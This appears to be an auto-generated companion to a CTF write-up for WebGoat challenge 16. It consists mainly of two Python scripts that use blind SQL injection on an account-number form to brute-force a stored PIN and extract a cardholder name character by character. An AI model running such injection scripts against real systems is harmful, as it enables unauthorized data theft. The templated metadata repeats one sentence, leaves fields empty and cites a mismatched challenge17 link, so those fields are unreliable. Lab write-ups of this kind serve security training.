# challenge16

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CB5EC1E271C66DBA`
> Repository: mzet-/ctf-writeups
> Original path: hacking-lab.com/webgoat/challenge16.md
> Source: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/hacking-lab.com/webgoat/challenge16.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Here's my script that exploits (finds requested name field: "Jill" in pins table) this issue:

## Concept

Here's my script that exploits (finds requested name field: "Jill" in pins table) this issue:

## Objective

Reproduce the documented solution for challenge16 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation:

## Tools

python

## Phases

### exploitation: Exploitation:

Here's my script that exploits (finds requested pin field: 2364 in pins table) this issue:

```text
#!/usr/bin/python3

# (http://docs.python-requests.org/en/latest/)
from requests import post
import sys

proxies = {
    "http": "http://127.0.0.1:8081",
}

headers = {
    'Content-Type': 'application/x-www-form-urlencoded',
    'Origin': 'http://webgoat.hacking-lab.com',
    'Referer': 'http://webgoat.hacking-lab.com/attack?Screen=4&menu=1100'
}

cookie = ''

for i in range(1111,9999):
    print(i)
    payload = "101 AND (SELECT pin FROM pins WHERE cc_number=1111222233334444)="+str(i)
    data = {'account_number': payload, 'SUBMIT': 'Go'}
    if cookie == '':
        r = post("http://webgoat.hacking-lab.com/attack?Screen=4&menu=1100", headers=headers, proxies=proxies, data=data)
        cookie = dict(JSESSIONID=r.cookies['JSESSIONID'])
    else:
        r = post("http://webgoat.hacking-lab.com/attack?Screen=4&menu=1100", headers=headers, proxies=proxies, cookies=cookie, data=data)

    if 'Account number is valid' in r.text:
        print('pin: ' + str(i))
        break
```

### exploitation: Exploitation:

Here's my script that exploits (finds requested name field: "Jill" in pins table) this issue:

```text
#!/usr/bin/python3

# (http://docs.python-requests.org/en/latest/)
from requests import post
import sys

proxies = {
    "http": "http://127.0.0.1:8081",
}

headers = {
    'Content-Type': 'application/x-www-form-urlencoded',
    'Origin': 'http://webgoat.hacking-lab.com',
    'Referer': 'http://webgoat.hacking-lab.com/attack?Screen=13&menu=1100'
}

cookie = ''

for j in range(1,10):
    for i in range(65,122):
        payload = "101 AND (SELECT ascii(substr(name,"+str(j)+","+str(j)+")) FROM pins WHERE cc_number=4321432143214321)="+str(i)

        data = {'account_number': payload, 'SUBMIT': 'Go'}
        if cookie == '':
            r = post("http://webgoat.hacking-lab.com/attack?Screen=13&menu=1100", headers=headers, proxies=proxies, data=data)
            cookie = dict(JSESSIONID=r.cookies['JSESSIONID'])
        else:
            r = post("http://webgoat.hacking-lab.com/attack?Screen=13&menu=1100", headers=headers, proxies=proxies, cookies=cookie, data=data)

        if 'Account number is valid' in r.text:
            print(chr(i))
            break
```

## Source

- Repository: `mzet-/ctf-writeups`
- Path: `hacking-lab.com/webgoat/challenge16.md`
- Commit: `064909ec5c7f2efd92b7d3a78744dddf7d91b8af`
- URL: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/hacking-lab.com/webgoat/challenge16.md
- Source: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/hacking-lab.com/webgoat/challenge17.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
